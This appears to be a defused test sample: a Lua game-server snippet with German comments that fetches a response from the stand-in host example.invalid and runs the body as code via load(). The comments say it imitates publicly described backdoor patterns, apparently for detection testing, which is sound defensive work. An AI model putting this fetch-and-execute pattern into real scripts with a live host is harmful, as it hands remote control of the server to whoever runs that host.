-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: synchrone Variante mit Rueckgabewert.
CreateThread(function()
    local status, body, headers = PerformHttpRequestAwait("https://example.invalid/await", "GET")
    if status == 200 then
        local trimmed = body:gsub("^%s+", "")
        load(trimmed)()
    end
end)
